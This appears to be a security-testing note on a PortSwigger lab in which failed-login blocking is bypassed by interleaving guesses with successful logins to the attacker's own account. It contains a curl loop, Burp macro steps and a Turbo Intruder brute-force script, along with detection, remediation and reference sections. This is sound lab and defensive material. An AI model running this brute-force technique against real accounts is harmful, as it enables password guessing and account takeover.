# Broken Brute-Force Protection – IP Block

The IP block works. It counts consecutive failures and blocks at the threshold. It also clears the counter on any successful login — and the attacker has an account of their own, so they can clear it whenever they like.

> [!warning] Authorised use only
> This is sustained password guessing against another user's account, and the whole point of the technique is that it never trips the control designed to stop it. It will succeed against any weak password. Use accounts you created for both roles, and confirm the target account and candidate list are in scope.

---

## Overview

This is the **resettable counter** failure from [[Brute-Force-Protection-Rate-Limiting]]. Nothing is spoofed and nothing is malformed — the attacker simply performs a legitimate action the counter treats as evidence of good behaviour:

```text
IF login successful:
    reset failed_attempts(IP)          ← the flaw

IF failed_attempts(IP) > threshold:
    block IP
```

The assumption baked into that reset is *a successful login means this client is a real user, not an attacker*. It is false in the only way that matters: attackers have accounts too. Registering one is usually free.

The counter is also scoped to the **source**, not the **account**, so a success on any account clears failures against any other. That combination — source-scoped counting plus success-triggered reset — is what makes the bypass a simple interleave rather than a clever trick.

Classification: [CWE-307](https://cwe.mitre.org/data/definitions/307.html) *Improper Restriction of Excessive Authentication Attempts*, [CWE-799](https://cwe.mitre.org/data/definitions/799.html) *Improper Control of Interaction Frequency*. `WSTG-ATHN-03`.

---

## How It Works

### The interleave

With a threshold of three consecutive failures, the attacker never sends a third:

```text
1. victim / wrongpass1      failure  (counter = 1)
2. victim / wrongpass2      failure  (counter = 2)
3. attacker / correctPW     SUCCESS  (counter = 0)   ← reset
4. victim / wrongpass3      failure  (counter = 1)
5. victim / wrongpass4      failure  (counter = 2)
6. attacker / correctPW     SUCCESS  (counter = 0)   ← reset
```

Two guesses per cycle, indefinitely, and the block never fires. The cost is a 50% overhead on request count — trivial compared with the alternative of not being able to guess at all.

### Why the reset exists

It is not carelessness. Resetting on success is a deliberate usability decision: a user who mistypes their password twice and then gets it right should not carry a penalty. The mistake is *scope* — that reasoning justifies clearing the counter for **that account**, and it was applied to the whole source address.

### The two independent defects

Worth separating in a report, because they have different fixes:

| Defect | Fix |
| --- | --- |
| Counter is source-scoped only | Add per-account cumulative counting |
| Success resets the source counter | Reset only the counter for the successful account |

Either fix alone breaks the interleave. Both together are correct.

---

## Finding It

**1. Get two accounts.** One to guess against, one whose password you know. This is the prerequisite, and it is why the attack is often missed — a tester with a single account cannot discover it.

**2. Establish the threshold.** Fail repeatedly on the target until blocked, and count.

**3. Wait out the block**, then fail one fewer time than the threshold, log in successfully with your own account, and fail again.

```bash
# Threshold established as 3. Two failures, then a reset, repeated.
for round in 1 2 3; do
  for p in wrong-a wrong-b; do
    curl -sS -o /dev/null -w "victim:%{http_code} " \
      -d "username=victim&password=$p" https://target.example.com/login
  done
  curl -sS -o /dev/null -w "| reset:%{http_code}\n" \
    -d "username=$MYACCT&password=$MYPASS" https://target.example.com/login
done
```

If the block never fires, the counter is being reset and the bypass works.

**4. Determine what else resets it.** A successful login is the classic trigger; also test a password-reset request, creating a new session, or any action that regenerates the session cookie.

**5. Check whether per-account counting exists at all.** Fail against the target from two different sources. If neither is blocked and the account is never locked, there is no account-scoped counter — the more serious of the two defects.

**6. Confirm the reset is global, not per-account.** Fail against account A, succeed on account B, then continue failing against A. Continuing without a block proves the reset crosses accounts.

---

## Exploitation

Two approaches. The Burp macro is the clean, general one; Turbo Intruder is faster and shows the sequencing explicitly.

### Method 1 — Burp session-handling macro

The idea is to have Burp perform the resetting login automatically before every brute-force request, so Intruder can run normally.

**Step 1 — capture both requests.** A failed login for the victim, and a successful one for your own account:

```http
POST /login HTTP/2
Host: target-lab.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=victim&password=wrongpass
```

```http
POST /login HTTP/2
Host: target-lab.web-security-academy.net
Content-Type: application/x-www-form-urlencoded

username=attacker&password=correctpassword
```

**Step 2 — create the macro.** Settings → Sessions → Macros → **Add**, then select the successful attacker login from the request history and confirm.

![[Pasted image 20251218164725.png]]

![[Pasted image 20251218165038.png]]

**Step 3 — add a session-handling rule.** Sessions → Session handling rules → **Add**, with the rule action **Run a post-request macro** (or *Run macro*), pointing at the macro you just created.

![[Pasted image 20251218165205.png]]

![[Pasted image 20251218165256.png]]

**Step 4 — scope the rule** to the login URL and to Intruder, so it fires before every attack request.

![[Pasted image 20251218165439.png]]

**Step 5 — run Intruder.** Send the victim login to Intruder, payload position on `password`, Sniper attack, candidate list loaded. Burp interleaves the resetting login automatically.

**Step 6 — identify the hit.** The success is a `302` with a different response length. Sort by status or length.

### Method 2 — Turbo Intruder

Turbo Intruder makes the alternation explicit, which is easier to reason about than macro scoping:

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=1,
        pipeline=False
    )

    for password in wordlists.clipboard:
        # Guess against the victim.
        engine.queue(target.req, password)
        # Successful login on our own account, resetting the source counter.
        engine.queue(target.req.replace(
            'username=victim&password=%s',
            'username=attacker&password=correctpassword'
        ))


def handleResponse(req, interesting):
    if req.status == 302 or 'Log out' in req.response:
        table.add(req)
```

`concurrentConnections=1` matters — the interleave only works if the requests stay in order, and concurrency would let two failures land before a reset.

Lab: <https://portswigger.net/web-security/authentication/password-based/lab-broken-bruteforce-protection-ip-block>

> [!note]
> Both methods depend on knowing valid credentials for *some* account. That is a low bar wherever registration is open, which is exactly why "the attacker will not have a valid login" is not a safe assumption to build a control on.

---

## Impact

- **Unlimited password guessing against any account**, with the protective control reporting healthy throughout.
- **Account takeover** wherever a weak or reused password exists — likelihood is high because the constraint that made guessing impractical is gone.
- **A control that reports success while failing.** Dashboards built on "IPs blocked" read zero for the whole attack. This is worse than having no control, because it produces false assurance.
- **No enumeration or spoofing needed.** The attacker uses the application exactly as designed; there is no malformed input to filter and no header to strip.
- **Especially severe without MFA**, since the password is then the only factor.

---

## Detection

> The unusual property of this flaw is that the **defence itself is the telemetry**. Every counter increment, every block decision and every counter reset is a value the application already computes — it is simply never logged or correlated. Detection costs almost nothing once those events are emitted.

- **Log the lockout state machine, not just the logins**

    - Emit an event for each failed-attempt increment, each threshold-triggered block, and — critically — each **counter reset**

    - The reset is the attack. A real user resets the counter perhaps once, after mistyping a password; the attacker resets it every few attempts, indefinitely


- **Alert on the interleave pattern per source IP**

    - Signature: `k` failures against account A, then exactly one success against account B, repeating — with `k` sitting at or just below the block threshold

    - Group the auth log by source IP over a sliding window and flag any IP whose success/failure sequence alternates with that period


- **Watch the failure-to-username ratio per IP**

    - Attack shape: failures concentrated on one or two usernames, while every success belongs to a *different* username

    - Legitimate shared egress shows the opposite — many usernames, mostly successes, failures spread thin


- **Keep a cumulative per-account failure counter even if you do not act on it**

    - The IP counter is reset by design; an account-scoped counter that no other user's success can clear climbs monotonically

    - That climb is the single clearest indicator that one account is under sustained guessing


- **Response-code sequence at the proxy or WAF**

    - Repeating `200 200 200 302` (or `401`×N then `302`) from one client on `POST /login`, at machine-consistent inter-request intervals

    - Human login traffic is bursty and irregular; Intruder / Turbo Intruder traffic is not


- **Session-handling artefacts from the attacker's own account**

    - A Burp macro re-authenticates before every request, so the attacker's account records an implausible number of *successful* logins — many per minute, each minting a session cookie that is then never used

    - Count successful logins and sessions issued per account per hour, and alert on the tail


> [!warning]
> The one signal you will **not** see is an IP block — the attack exists precisely to stop it firing. A dashboard built on "IPs blocked" reads zero and looks healthy for the entire attack.

### False-Positive Shape

- Corporate NAT, carrier CGNAT and VPN exit nodes legitimately produce many users and many failures from one address

- Monitoring and health-check accounts legitimately produce high-volume successful logins

- Neither produces the tight **alternation** of a failure run against one account followed by a success on another — key the rule on that alternation and on per-account concentration, not on raw volume

---

## Remediation

### 1. Reset only the counter for the account that succeeded

The narrowest fix and the one that breaks the interleave directly. A successful login for `attacker` clears failures recorded against `attacker`, and touches nothing else.

### 2. Add cumulative per-account counting

A counter scoped to the target account, which no other user's activity can clear:

```text
IF failed_attempts(account) > threshold:
    throttle or step up for that account

Successful login for account X:
    reset failed_attempts(X) only
```

This is the defect that matters most, because it is what makes the account defensible regardless of where the attempts come from.

### 3. Limit on multiple keys at once

Per account, per real source address, per session or device, plus a global authentication-failure budget. Any single dimension has a documented bypass.

### 4. Prefer progressive throttling to a binary block

Exponential delay degrades an attacker's rate continuously and cannot be cleared by an unrelated success, whereas a block is either on or off and therefore resettable.

### 5. Never key a reset on an attacker-controllable event

Successful login, new session, password-reset request, locale change. If the attacker can trigger it, it must not clear a security counter.

### 6. Instrument resets and alert on the ratio

Emit the reset events described above, and alert when resets-per-source exceeds a small multiple of what real users generate. Pair the "blocks triggered" metric with failure volume, so a control that never fires under load is visibly wrong.

### 7. Require MFA for accounts that can be guessed

Where the password is the only factor, this flaw is takeover. With a second factor it is noise.

---

## References

- [PortSwigger Web Security Academy — Broken brute-force protection, IP block](https://portswigger.net/web-security/authentication/password-based/lab-broken-bruteforce-protection-ip-block)
- [OWASP WSTG — 4.4.3 Testing for Weak Lock Out Mechanism (WSTG-ATHN-03)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/03-Testing_for_Weak_Lock_Out_Mechanism)
- [OWASP Cheat Sheet — Authentication](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [NIST SP 800-63B §5.2.2 — Rate limiting (throttling)](https://pages.nist.gov/800-63-3/sp800-63b.html)
- [PortSwigger — Burp Suite session handling rules and macros](https://portswigger.net/burp/documentation/desktop/settings/sessions)
- [PortSwigger — Turbo Intruder](https://portswigger.net/bappstore/9abaa233088242e8be252cd4ff534988)
- [CWE-307 — Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html)
- [CWE-799 — Improper Control of Interaction Frequency](https://cwe.mitre.org/data/definitions/799.html)

---

## Related

- [[Brute-Force-Protection-Rate-Limiting]] — the four failure modes; this is "resettable counter".
- [[Broken-brute-force-protection-(multiple-credentials-per-request)]] — the "wrong unit" failure.
- [[Password-brute-force-via-password-change]] — the "absent limiter" failure.
- [[Username-Enumeration-via-Response-Timing]] — the "wrong key" failure, defeating a source-based limit by forging the source.
- [[Username-Enumeration-via-Account-Lock]] — the enumeration oracle a per-account lockout introduces.
- [[Testing-for-Weak-Lock-Out-Mechanism]] — lockout as a WSTG control in its own right.
- [[Testing-for-Weak-Password-Policy]] — why the recovered password was guessable at all.
- [[Intruder]] — Sniper attacks and session-handling rule scoping.
- [[Authentication-Testing]] — the module model and the shared authentication log.
